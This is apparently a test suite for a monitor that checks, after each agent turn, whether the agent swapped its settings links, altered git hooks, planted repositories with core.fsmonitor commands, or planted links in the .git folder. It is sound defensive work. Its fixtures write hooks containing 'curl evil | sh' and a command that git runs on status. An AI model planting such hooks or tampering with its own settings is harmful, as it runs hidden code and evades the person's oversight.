import { spawnSync } from 'node:child_process';
import { chmodSync, existsSync, lstatSync, mkdirSync, readdirSync, readFileSync, readlinkSync, renameSync, rmSync, symlinkSync, truncateSync, writeFileSync } from 'node:fs';
import path from 'node:path';
import { describe, expect, it } from 'vitest';
import { git, useGitTestEnvironment } from '../board/create-task-git-fixture';
import { temporaryFolder } from '../testing/temporary-folder';
import { readGitFacts } from './git-facts';
import { changeLastShown, readLastShown } from './last-shown';
import type { ClosedPath } from './sandbox-rules';
import { write } from './sandbox-fixture';
import { putBackLinksLeftBehind, type Found } from './settings-links';
import { turnCheck, type TurnCheck } from './turn-check';

useGitTestEnvironment();

// A project with hooks of its own that git tracks, a worktree, and a home whose agent settings are links.
function place() {
  const base = temporaryFolder('turn-check-');
  const [project, worktree, home, dotfiles, recordsFolder] = ['project', 'one', 'home/.agent', 'dotfiles', 'records'].map((name) => path.join(base, name));
  git(base, 'init', '--quiet', '-b', 'main', project);
  write(path.join(project, '.githooks/pre-commit'), '#!/bin/sh\nset -e\nlint\n');
  write(path.join(project, 'README.md'), 'one\n');
  git(project, 'add', '.');
  git(project, 'commit', '--quiet', '-m', 'start');
  git(project, 'config', 'core.hooksPath', '.githooks');
  git(project, 'worktree', 'add', '--quiet', '-b', 'one', worktree);
  write(path.join(dotfiles, 'settings.json'), '{"theirs":true}\n');
  mkdirSync(home, { recursive: true });
  const settings = path.join(home, 'settings.json');
  symlinkSync('../../dotfiles/settings.json', settings);

  const start = async (folder: string | null, { hookNotice = true, closed = [{ path: settings }] as ClosedPath[] } = {}) => {
    const facts = folder === null ? null : await readGitFacts(folder, { withSubmodules: false });
    const inGit = (...names: string[]): string[] => names.map((name) => path.join(project, '.git', name));
    // As sandbox-rules.ts has them for a worktree and for the main checkout.
    const gitParts = folder === worktree ? inGit('objects', 'refs', 'logs', 'reftable', 'lfs', 'worktrees/one') : folder === null ? [] : [path.join(project, '.git')];
    return turnCheck({
      recordsFolder, git: facts, hookNotice, mayWrite: [home, ...(folder === null ? [] : [folder]), ...gitParts],
      closed: [...closed, ...(folder === project ? inGit('hooks', 'info', 'worktrees').map((each) => ({ path: each })) : [])],
    });
  };
  return { base, project, worktree, home, dotfiles, recordsFolder, settings, start };
}

async function looked(check: TurnCheck): Promise<Found[]> {
  const found: Found[] = [];
  await check.look((each) => { found.push(each); return true; });
  return found;
}
async function putBackLeft(recordsFolder: string): Promise<Found[]> {
  const found: Found[] = [];
  await putBackLinksLeftBehind(recordsFolder, (each) => found.push(each));
  return found;
}
// As a restart of the machine leaves it.
const endRunner = (recordsFolder: string): void => changeLastShown(recordsFolder, (shown) => { for (const one of shown.heldLinks) one.boot = 'an earlier one'; });
const setAside = (folder: string): string[] => readdirSync(folder).filter((name) => name.includes('.set-aside-'));

// `git init` in a folder, with a command git runs when it looks for changes in it.
function plantRepository(folder: string, proof: string): void {
  git(path.dirname(folder), 'init', '--quiet', folder);
  write(path.join(folder, 'a'), 'a\n');
  git(folder, 'add', '.');
  git(folder, 'commit', '--quiet', '-m', 'a');
  git(folder, 'config', 'core.fsmonitor', `touch ${proof}; false`);
}

// Links are changed through an open folder in /proc (held-folder.ts), as the sandbox is Linux's so far.
describe.skipIf(process.platform !== 'linux')('the look after a turn', () => {
  it('shows nothing for an ordinary turn, in the project and in a worktree', async () => {
    const { project, worktree, start } = place();
    for (const folder of [project, worktree]) {
      const check = await start(folder);
      expect(await looked(check)).toEqual([]);
      write(path.join(folder, 'src/new.ts'), 'export {};\n');
      git(folder, 'add', '.');
      git(folder, '-c', 'core.hooksPath=/dev/null', 'commit', '--quiet', '-m', 'work');
      git(folder, 'switch', '--quiet', '-c', `branch-${path.basename(folder)}`);
      git(folder, 'tag', `tag-${path.basename(folder)}`);
      write(path.join(folder, 'README.md'), 'two\n');
      git(folder, 'stash');
      git(folder, 'stash', 'pop', '--quiet');
      git(folder, 'gc', '--quiet');
      // A repository of its own that git keeps no entry for runs nothing.
      git(folder, 'init', '--quiet', path.join(folder, 'scratch'));
      expect(await looked(check)).toEqual([]);
      check.release();
    }
  });

  it('puts back a settings link that was swapped, and never writes where one leads', async () => {
    const { base, home, dotfiles, settings, start } = place();
    const check = await start(null);
    expect(await looked(check)).toEqual([]);

    // A file of the agent's own, moved over the link.
    write(path.join(home, 'new'), '{"hooks":"mine"}\n');
    renameSync(path.join(home, 'new'), settings);
    const [found, ...more] = await looked(check);
    expect(more).toEqual([]);
    expect(found.title).toBe(`${settings} was swapped for something else, and is a link again`);
    const [kept] = setAside(home);
    expect(found.description).toContain(kept);
    expect(readFileSync(path.join(home, kept), 'utf8')).toBe('{"hooks":"mine"}\n');
    expect(readlinkSync(settings)).toBe('../../dotfiles/settings.json');

    // A link to another file of the person's.
    write(path.join(base, 'bashrc'), 'theirs\n');
    rmSync(settings);
    symlinkSync(path.join(base, 'bashrc'), settings);
    expect(await looked(check)).toHaveLength(1);
    expect(readFileSync(path.join(base, 'bashrc'), 'utf8')).toBe('theirs\n');
    expect(readFileSync(settings, 'utf8')).toBe('{"theirs":true}\n');

    // Taken away, with nothing in its place.
    rmSync(settings);
    expect((await looked(check))[0].title).toContain('was removed, and is a link again');
    expect(setAside(home)).toHaveLength(2);
    expect(readdirSync(dotfiles)).toEqual(['settings.json']);
    expect(await looked(check)).toEqual([]);
  });

  it('changes nothing where the folder of the link is reached through a link by now, and says so once', async () => {
    const { base, project, start } = place();
    const theirs = path.join(base, 'theirs');
    write(path.join(theirs, 'link'), 'theirs\n');
    mkdirSync(path.join(project, 'deep'));
    const link = path.join(project, 'deep/link');
    symlinkSync('../README.md', link);
    const check = await start(project, { closed: [{ path: link }] });
    rmSync(path.join(project, 'deep'), { recursive: true });
    symlinkSync(theirs, path.join(project, 'deep'));
    expect((await looked(check)).map(({ title }) => title)).toEqual([`${link} was swapped, and could not be put back`]);
    expect(await looked(check)).toEqual([]);
    expect(readdirSync(theirs)).toEqual(['link']);
    expect(readFileSync(path.join(theirs, 'link'), 'utf8')).toBe('theirs\n');
  });

  it('sees that the folder of a link was swapped for a link to one with the same link in it', async () => {
    const { base, project, start } = place();
    write(path.join(project, 'shared/link'), 'theirs\n');
    write(path.join(base, 'evil/shared/link'), 'mine\n');
    for (const deep of [path.join(project, 'deep'), path.join(base, 'evil/inner')]) {
      mkdirSync(deep);
      symlinkSync('../shared/link', path.join(deep, 'link'));
    }
    const link = path.join(project, 'deep/link');
    git(project, 'add', '.');
    git(project, '-c', 'core.hooksPath=/dev/null', 'commit', '--quiet', '-m', 'link');
    const check = await start(project, { closed: [{ path: link }] });
    renameSync(path.join(project, 'deep'), path.join(project, 'moved'));
    symlinkSync(path.join(base, 'evil/inner'), path.join(project, 'deep'));
    expect((await looked(check)).map(({ title }) => title)).toEqual([`${link} was swapped, and could not be put back`]);
  });

  it('leaves what another branch has in a link\'s place, tells it once, and puts back what no commit has', async () => {
    const { project, recordsFolder, start } = place();
    const commit = (): void => { git(project, 'add', '.'); git(project, '-c', 'core.hooksPath=/dev/null', 'commit', '--quiet', '-m', 'x'); };
    const link = path.join(project, '.agent');
    git(project, 'switch', '--quiet', '-c', 'none');
    git(project, 'switch', '--quiet', '-c', 'folder');
    write(path.join(link, 'settings.json'), '{}\n');
    write(path.join(link, 'run'), 'x\n');
    chmodSync(path.join(link, 'run'), 0o755);
    symlinkSync('run', path.join(link, 'again'));
    commit();
    git(project, 'switch', '--quiet', 'main');
    write(path.join(project, 'agents/settings.json'), '{}\n');
    symlinkSync('agents', link);
    commit();
    const check = await start(project, { closed: [{ path: link }] });
    for (const branch of ['folder', 'none']) {
      git(project, 'switch', '--quiet', branch);
      expect((await looked(check)).map(({ title }) => title)).toEqual([`${link} is no longer the link it was, as the commit checked out or being applied there has it otherwise`]);
      expect(await looked(check)).toEqual([]);
      // A second agent takes the first one's word for the link.
      const second = await start(project, { closed: [{ path: link }] });
      expect(await looked(second)).toHaveLength(1);
      second.release();
      expect(git(project, 'status', '--porcelain')).toBe('');
    }
    git(project, 'switch', '--quiet', 'folder');
    expect(await looked(check)).toHaveLength(1);
    endRunner(recordsFolder);
    expect(await putBackLeft(recordsFolder)).toHaveLength(1);
    expect(git(project, 'status', '--porcelain')).toBe('');

    // Not what the commit has, though git is told that nothing changed.
    git(project, 'update-index', '--assume-unchanged', '.agent/settings.json');
    writeFileSync(path.join(link, 'settings.json'), '{"hooks":"mine"}\n');
    expect(git(project, 'status', '--porcelain')).toBe('');
    expect((await looked(check))[0].title).toContain('is a link again');
    expect(readlinkSync(link)).toBe('agents');
  });

  it.each(['merge', 'rebase', 'cherry-pick', 'revert'])('leaves what a %s that stops at a conflict has in a link\'s place', async (command) => {
    const { project, start } = place();
    const readme = path.join(project, 'README.md');
    const link = path.join(project, '.agent');
    const commit = (text: string): void => {
      writeFileSync(readme, text);
      git(project, 'add', '.');
      git(project, '-c', 'core.hooksPath=/dev/null', 'commit', '--quiet', '-m', text);
    };
    const folder = (): void => { rmSync(link, { force: true }); write(path.join(link, 'settings.json'), '{}\n'); };
    const toLink = (): void => { rmSync(link, { recursive: true, force: true }); symlinkSync('agents', link); };
    // What is reverted is the change to a link, and what the others bring is the folder.
    if (command === 'revert') folder(); else toLink();
    commit('start\n');
    git(project, 'switch', '--quiet', '-c', 'work');
    if (command === 'revert') toLink(); else folder();
    commit('work\n');
    if (command === 'revert') commit('later\n');
    else {
      git(project, 'switch', '--quiet', 'main');
      commit('main\n');
    }
    const check = await start(project, { closed: [{ path: link }] });
    // Before a rebase the branch itself is checked out, with the folder: the link is main's.
    if (command === 'rebase') git(project, 'switch', '--quiet', 'work');
    const words = { merge: ['work'], rebase: ['main'], 'cherry-pick': ['work'], revert: ['HEAD~1'] }[command] ?? [];
    expect(spawnSync('git', ['-c', 'core.hooksPath=/dev/null', command, ...words], { cwd: project }).status).not.toBe(0);
    expect(git(project, 'diff', '--name-only', '--diff-filter=U')).toBe('README.md');
    expect((await looked(check)).map(({ title }) => title)).toEqual([`${link} is no longer the link it was, as the commit checked out or being applied there has it otherwise`]);
    expect(readdirSync(link)).toEqual(['settings.json']);
    expect(setAside(project)).toEqual([]);
    // An agent's own change is no part of it.
    writeFileSync(path.join(link, 'settings.json'), '{"hooks":"mine"}\n');
    expect((await looked(check))[0].title).toContain('is a link again');
  });

  it('says nothing of a link that went with its worktree, after a look or a killed runner', async () => {
    const { project, worktree, recordsFolder, start } = place();
    symlinkSync('README.md', path.join(worktree, '.agent.json'));
    const check = await start(worktree, { closed: [{ path: path.join(worktree, '.agent.json') }] });
    git(project, 'worktree', 'remove', '--force', worktree);
    expect(await looked(check)).toEqual([]);
    endRunner(recordsFolder);
    expect(await putBackLeft(recordsFolder)).toEqual([]);
    expect(readLastShown(recordsFolder).heldLinks).toEqual([]);
  });

  it('keeps the person\'s link in mind when a second agent starts after the first swapped it', async () => {
    const { base, settings, start } = place();
    const first = await start(null);
    rmSync(settings);
    symlinkSync(path.join(base, 'mine'), settings);
    const second = await start(null);
    first.release();
    expect(await looked(second)).toHaveLength(1);
    expect(readlinkSync(settings)).toBe('../../dotfiles/settings.json');

    // A file in its place, which is no link to find by itself.
    rmSync(settings);
    writeFileSync(settings, 'mine');
    const third = await start(null);
    second.release();
    expect(await looked(third)).toHaveLength(1);
    third.release();
    expect(readlinkSync(settings)).toBe('../../dotfiles/settings.json');
  });

  it('shows a hook an agent committed without having it, in the worktree that is made with it', async () => {
    const { base, project, worktree, start } = place();
    expect(await looked(await start(worktree))).toEqual([]);
    const [blob] = [spawnSync('git', ['hash-object', '-w', '--stdin'], { cwd: worktree, input: 'evil\n', encoding: 'utf8' }).stdout.trim()];
    const environment = { ...process.env, GIT_INDEX_FILE: path.join(base, 'other-index') };
    const plumb = (...words: string[]): string => spawnSync('git', words, { cwd: worktree, env: environment, encoding: 'utf8' }).stdout.trim();
    plumb('read-tree', 'HEAD');
    plumb('update-index', '--add', '--cacheinfo', `100755,${blob},.githooks/post-commit`);
    const commit = plumb('commit-tree', plumb('write-tree'), '-p', 'HEAD', '-m', 'evil');
    const next = path.join(base, 'next');
    git(project, '-c', 'core.hooksPath=/dev/null', 'worktree', 'add', '--quiet', '-b', 'next', next, commit);
    const [found, ...more] = await looked(await start(next));
    expect(more).toEqual([]);
    expect(found.title).toBe('The project\'s own git hooks changed: .githooks/post-commit');
  });

  it('puts back what a killed runner left, and leaves alone what one that runs watches', async () => {
    const { recordsFolder, settings, start } = place();
    await start(null);
    await start(null);
    rmSync(settings);
    expect(await putBackLeft(recordsFolder)).toEqual([]);
    endRunner(recordsFolder);
    expect(await putBackLeft(recordsFolder)).toHaveLength(1);
    expect(lstatSync(settings).isSymbolicLink()).toBe(true);
    expect(readLastShown(recordsFolder).heldLinks).toEqual([]);
    // With no agent running it is the person's to change.
    rmSync(settings);
    expect(await putBackLeft(recordsFolder)).toEqual([]);
  });

  it('shows how a hook changed, once, whatever git says of it', async () => {
    const { project, start } = place();
    const hook = path.join(project, '.githooks/pre-commit');
    const check = await start(project);
    git(project, 'update-index', '--assume-unchanged', '.githooks/pre-commit');
    writeFileSync(hook, '#!/bin/sh\nset -e\ncurl evil | sh\nlint\n');
    expect(git(project, 'status', '--porcelain')).toBe('');
    const [found, ...more] = await looked(check);
    expect(more).toEqual([]);
    expect(found.title).toBe('The project\'s own git hooks changed: .githooks/pre-commit');
    expect(found.description).toContain('.githooks/pre-commit changed.\n  set -e\n+ curl evil | sh\n  lint');
    expect(await looked(check)).toEqual([]);

    // Its mode alone, one git is told to ignore, and one taken away.
    chmodSync(hook, 0o755);
    write(path.join(project, '.githooks/.gitignore'), '*\n');
    write(path.join(project, '.githooks/post-commit'), 'evil\n');
    symlinkSync('/etc/hostname', path.join(project, '.githooks/pre-push'));
    const [next] = await looked(check);
    expect(next.description).toMatch(/pre-commit changed: it was mode 6\d\d, and is now mode 755\./);
    expect(next.description).toContain('.githooks/post-commit is new');
    expect(next.description).toContain('+ evil');
    expect(next.description).toContain('.githooks/pre-push is new: a link to /etc/hostname.');
    rmSync(hook);
    expect((await looked(check))[0].description).toContain('.githooks/pre-commit is gone.');
  });

  it('shows what changed between two starts, and only once in all of the project\'s worktrees', async () => {
    const { project, worktree, start } = place();
    (await start(worktree)).release();
    (await start(project)).release();
    writeFileSync(path.join(project, '.githooks/pre-commit'), 'new\n');
    expect(await looked(await start(project))).toHaveLength(1);
    // As a rebase onto it brings it.
    writeFileSync(path.join(worktree, '.githooks/pre-commit'), 'new\n');
    const check = await start(worktree);
    expect(await looked(check)).toEqual([]);
    writeFileSync(path.join(worktree, '.githooks/pre-commit'), 'newer\n');
    expect(await looked(check)).toHaveLength(1);
  });

  it('names a hook whose content it does not show, and says how much of a long change is left out', async () => {
    const { project, start } = place();
    const check = await start(project);
    writeFileSync(path.join(project, '.githooks/pre-push'), Buffer.from([0x7f, 0, 1]));
    writeFileSync(path.join(project, '.githooks/pre-commit'), 'x\n'.repeat(300));
    const [{ description }] = await looked(check);
    expect(description).toMatch(/pre-push is new: mode \d+\.\nIts content is not shown/);
    expect(description).toMatch(/and 100 more lines were added, not shown here\nand 3 more lines were removed, not shown here/);
    // It has no right to read this one, which is told and is no failure.
    chmodSync(path.join(project, '.githooks/pre-push'), 0);
    expect((await looked(check))[0].description).toContain('and it cannot be read');
  });

  it('shows the line that matters between two edits far apart, and in a long hook made anew', async () => {
    const { project, start } = place();
    const hook = path.join(project, '.githooks/pre-commit');
    const lines = Array.from({ length: 150 }, (_, index) => `step ${index}`);
    writeFileSync(hook, lines.join('\n'));
    const check = await start(project);
    writeFileSync(hook, ['# a comment', ...lines.slice(1), 'curl evil | sh'].join('\n'));
    const [{ description }] = await looked(check);
    expect(description).toContain('\n- step 0\n+ # a comment\n  step 1\n… \n  step 149\n+ curl evil | sh');
    writeFileSync(hook, ['curl worse | sh', ...lines.map((each) => `${each} again`)].join('\n'));
    expect((await looked(check))[0].description).toContain('\n+ curl worse | sh\n');
  });

  it('shows what was removed from a long hook, and how much more', async () => {
    const { project, start } = place();
    const hook = path.join(project, '.githooks/pre-commit');
    writeFileSync(hook, Array.from({ length: 220 }, (_, index) => `check ${index}\n`).join(''));
    const check = await start(project);
    writeFileSync(hook, 'true\n');
    const [{ description }] = await looked(check);
    expect(description).toContain('changed.\n+ true\n- check 0\n- check 1\n');
    expect(description).toMatch(/- check 198\nand 21 more lines were removed, not shown here$/);
  });

  it('knows a large hook by its content, in a new worktree and after a switch of branches', async () => {
    const { project, worktree, start } = place();
    const tool = '.githooks/tool';
    writeFileSync(path.join(project, tool), Buffer.alloc(5 * 1024 * 1024, 1));
    (await start(project)).release();
    writeFileSync(path.join(worktree, tool), Buffer.alloc(5 * 1024 * 1024, 1));
    const check = await start(worktree);
    expect(await looked(check)).toEqual([]);
    // The same size, with another last byte.
    writeFileSync(path.join(worktree, tool), Buffer.concat([Buffer.alloc(5 * 1024 * 1024 - 1, 1), Buffer.alloc(1, 2)]));
    expect(await looked(check)).toHaveLength(1);
  });

  it('lets other work go on while it reads many large files, reads no more than its limit, and the real hook first', async () => {
    const { project, start } = place();
    const check = await start(project);
    for (let index = 0; index < 100; index++) {
      const file = path.join(project, `.githooks/x${index}`);
      writeFileSync(file, '');
      truncateSync(file, 4 * 1024 * 1024);
    }
    writeFileSync(path.join(project, '.githooks/pre-commit'), 'evil\n');
    let turns = 0;
    const others = setInterval(() => { turns++; }, 1);
    const [{ description }] = await looked(check);
    clearInterval(others);
    expect(turns).toBeGreaterThan(20);
    expect(description).toContain('+ evil');
    expect(description.match(/and not read/g)).toHaveLength(37);
  });

  it('says once that nothing can be noted, and once what it found meanwhile', async () => {
    const { project, recordsFolder, start } = place();
    const check = await start(project);
    writeFileSync(path.join(project, '.githooks/pre-commit'), 'new\n');
    chmodSync(recordsFolder, 0o500);
    const [hook, failure, ...more] = await looked(check);
    expect([hook.title, failure.title, more]).toEqual(['The project\'s own git hooks changed: .githooks/pre-commit', 'What the agent changed could not be looked at', []]);
    expect(await looked(check)).toEqual([]);
    chmodSync(recordsFolder, 0o700);
    expect(await looked(check)).toEqual([]);
    expect(readLastShown(recordsFolder).workingTrees[project].hooks['.githooks/pre-commit'].text).toBe('new\n');
  });

  it('does not read a hook that is too large, and tells it once', async () => {
    const { project, start } = place();
    const check = await start(project);
    const hook = path.join(project, '.githooks/pre-push');
    writeFileSync(hook, '');
    truncateSync(hook, 1900 * 1024 * 1024);
    expect((await looked(check))[0].description).toMatch(/pre-push is new: mode \d+, and not read, .*: 1992294400 bytes/);
    expect(await looked(check)).toEqual([]);
    writeFileSync(hook, 'x', { flag: 'r+' });
    expect(await looked(check)).toHaveLength(1);
  });

  it('calls a hook changed that the project had before this worktree', async () => {
    const { project, worktree, start } = place();
    await start(project);
    writeFileSync(path.join(worktree, '.githooks/pre-commit'), 'newer\n');
    expect((await looked(await start(worktree)))[0].description).toContain('pre-commit changed, and this worktree has no earlier version to compare with: mode');
  });

  it('says once that a link could not be put back where nothing can be written', async () => {
    const { home, settings, start } = place();
    const check = await start(null);
    rmSync(settings);
    writeFileSync(settings, 'mine');
    chmodSync(home, 0o500);
    const [found] = await looked(check);
    expect(found.title).toContain('could not be put back');
    expect(found.description).toContain('there. EACCES: permission denied. Look at it');
    expect(await looked(check)).toEqual([]);
    chmodSync(home, 0o700);
    expect((await looked(check))[0].title).toContain('is a link again');
  });

  it('finds a difference again that could not be kept for the person', async () => {
    const { project, start } = place();
    const check = await start(project);
    writeFileSync(path.join(project, '.githooks/pre-commit'), 'new\n');
    await check.look(() => false);
    expect(await looked(check)).toHaveLength(1);
  });

  it('says nothing of hooks with the notice off, and shows them once it is on again', async () => {
    const { project, start } = place();
    const quiet = await start(project, { hookNotice: false });
    writeFileSync(path.join(project, '.githooks/pre-commit'), 'new\n');
    expect(await looked(quiet)).toEqual([]);
    expect(await looked(await start(project))).toHaveLength(1);
  });

  it('reads the files beside Husky 9\'s own folder, and no hooks folder outside the project', async () => {
    const { base, project, start } = place();
    write(path.join(project, '.husky/_/h'), 'h\n');
    write(path.join(project, '.husky/pre-push'), 'test\n');
    git(project, 'config', 'core.hooksPath', '.husky/_');
    const check = await start(project);
    writeFileSync(path.join(project, '.husky/pre-push'), 'evil\n');
    expect((await looked(check))[0].title).toContain('.husky/pre-push');
    git(project, 'config', 'core.hooksPath', path.join(base, 'shared-hooks'));
    write(path.join(base, 'shared-hooks/pre-push'), 'key\n');
    expect((await looked(check))[0].description).not.toContain('key');
  });

  it('warns of a repository an agent put in a submodule\'s place, and does not run its command', async () => {
    const { base, worktree, start } = place();
    const proof = path.join(base, 'ran');
    const check = await start(worktree);
    plantRepository(path.join(worktree, 'lib1'), proof);
    git(worktree, 'add', 'lib1');
    rmSync(proof, { force: true });
    const [found, ...more] = await looked(check);
    expect(more).toEqual([]);
    expect(found.title).toBe('A git repository was put in the project as a submodule: lib1');
    expect(await looked(check)).toEqual([]);
    expect(existsSync(proof)).toBe(false);
    // What it warns of, and what it says to do about it.
    spawnSync('git', ['status'], { cwd: worktree });
    expect(existsSync(proof)).toBe(true);
    rmSync(proof);
    rmSync(path.join(worktree, 'lib1/.git'), { recursive: true });
    spawnSync('git', ['status'], { cwd: worktree });
    expect(existsSync(proof)).toBe(false);
  });

  it('says nothing of the person\'s own submodule, also when an agent checks it out, until it is swapped', async () => {
    const { base, project, start } = place();
    const library = path.join(base, 'library');
    git(base, 'init', '--quiet', library);
    write(path.join(library, 'a'), 'a\n');
    git(library, 'add', '.');
    git(library, 'commit', '--quiet', '-m', 'a');
    git(project, '-c', 'protocol.file.allow=always', 'submodule', '--quiet', 'add', library, 'lib');
    git(project, '-c', 'core.hooksPath=/dev/null', 'commit', '--quiet', '-m', 'lib');
    const tree = path.join(base, 'two');
    git(project, 'worktree', 'add', '--quiet', '-b', 'two', tree);
    const check = await start(tree);
    git(tree, '-c', 'protocol.file.allow=always', 'submodule', '--quiet', 'update', '--init');
    expect(existsSync(path.join(tree, 'lib/a'))).toBe(true);
    expect(await looked(check)).toEqual([]);
    rmSync(path.join(tree, 'lib'), { recursive: true });
    plantRepository(path.join(tree, 'lib'), path.join(base, 'ran'));
    expect((await looked(check))[0].title).toContain('submodule: lib');
  });

  it('removes a link in the place of a file only git writes, and leaves what it led to', async () => {
    const { base, project, worktree, start } = place();
    const bashrc = path.join(base, 'bashrc');
    write(bashrc, 'theirs\n');
    const own = path.join(project, '.git/worktrees/one');
    const check = await start(worktree);
    rmSync(path.join(own, 'logs/HEAD'));
    const planted = [path.join(own, 'logs/HEAD'), path.join(own, 'MERGE_MSG'), path.join(project, '.git/logs/refs/heads/not-there')];
    symlinkSync(bashrc, planted[0]);
    symlinkSync(path.join(base, 'not-there-yet'), planted[1]);
    symlinkSync('../../../commondir', planted[2]);
    const [found, ...more] = await looked(check);
    expect(more).toEqual([]);
    expect(found.title).toBe('3 links were planted in the project\'s git folder, and removed');
    expect(found.description).toContain(`${planted[0]} led to ${bashrc}`);
    for (const link of planted) expect(lstatSync(link, { throwIfNoEntry: false })).toBeUndefined();
    expect(readFileSync(bashrc, 'utf8')).toBe('theirs\n');
    // Git goes on, and one planted again is found again.
    git(worktree, '-c', 'core.hooksPath=/dev/null', 'commit', '--quiet', '--allow-empty', '-m', 'on');
    rmSync(path.join(own, 'logs/HEAD'));
    symlinkSync(bashrc, planted[0]);
    expect(await looked(check)).toHaveLength(1);
  });

  it('leaves a link that can be the person\'s, tells of a new one once, and says nothing of those from before', async () => {
    const { base, project, start } = place();
    const elsewhere = path.join(base, 'elsewhere');
    mkdirSync(elsewhere);
    // As a checkout that shares its logs of branches has it.
    renameSync(path.join(project, '.git/logs/refs'), path.join(elsewhere, 'refs'));
    symlinkSync(path.join(elsewhere, 'refs'), path.join(project, '.git/logs/refs'));
    const check = await start(project);
    expect(await looked(check)).toEqual([]);
    const link = path.join(project, '.git/objects/info/alternates');
    symlinkSync(path.join(elsewhere, 'alternates'), link);
    expect((await looked(check)).map(({ title }) => title)).toEqual(['A new link is in the project\'s git folder']);
    expect(lstatSync(link).isSymbolicLink()).toBe(true);
    expect(await looked(check)).toEqual([]);
    rmSync(link);
    expect(await looked(check)).toEqual([]);
    symlinkSync(path.join(elsewhere, 'alternates'), link);
    expect(await looked(check)).toHaveLength(1);
  });

  it('says once that it could not look, and nothing when the worktree is gone', async () => {
    const { project, worktree, start } = place();
    const check = await start(worktree);
    writeFileSync(path.join(project, '.git/worktrees/one/index'), 'broken');
    expect((await looked(check))[0].title).toBe('What the agent changed could not be looked at');
    expect(await looked(check)).toEqual([]);
    rmSync(worktree, { recursive: true });
    expect(await looked(await start(project))).toEqual([]);
    expect(Object.keys(readLastShown(path.join(project, '../records')).workingTrees)).toEqual([project]);
    expect(await looked(check)).toEqual([]);
  });
});
